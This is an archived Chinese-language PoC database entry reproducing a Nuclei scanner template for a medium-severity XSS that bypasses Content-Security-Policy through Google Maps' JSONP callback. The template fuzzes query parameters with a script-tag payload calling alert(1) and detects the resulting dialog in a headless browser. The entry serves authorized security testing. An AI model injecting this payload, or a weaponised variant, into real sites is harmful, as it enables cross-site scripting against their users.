---
title: 'google-maps-csp-bypass: Content-Security-Policy Bypass - Google Maps'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Maps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/mIFA0tgYVp4LGHrw2gtWKkpTSQq29g9LWhcVjKJ2ITlVNVeYVR6xEbHaRBXkSZJIDB_hZd50pvqUCItlrn2tnlaYg494-wcK_jFmOFaEdPfJZWO-iw
references:
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://csplite.com/csp/test42/
- https://s4e.io/tools/google-maps-ru-content-security-policy-bypass-scanner
- https://github.com/google-map-react/google-map-react/issues/1228
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# google-maps-csp-bypass: Content-Security-Policy Bypass - Google Maps

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mIFA0tgYVp4LGHrw2gtWKkpTSQq29g9LWhcVjKJ2ITlVNVeYVR6xEbHaRBXkSZJIDB_hZd50pvqUCItlrn2tnlaYg494-wcK_jFmOFaEdPfJZWO-iw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Maps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps.google.com/maps/api/js?sensor=false&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_csp_xss == true"
# digest: 4a0a00473045022068f708c785c962f078cb146ea669ac8b39aa8bf54a442a517777b532870f25c8022100f2c9a25f472bb6cec062269c4f9e654d7a0ff670adad07dfc8f8c65e65f7ca85:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-csp-bypass-content-security-policy-bypass-google-maps.yaml`](../../pocs/2025/2025_google-maps-csp-bypass-content-security-policy-bypass-google-maps.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-csp-bypass.yaml
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://csplite.com/csp/test42/
- https://s4e.io/tools/google-maps-ru-content-security-policy-bypass-scanner
- https://github.com/google-map-react/google-map-react/issues/1228
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
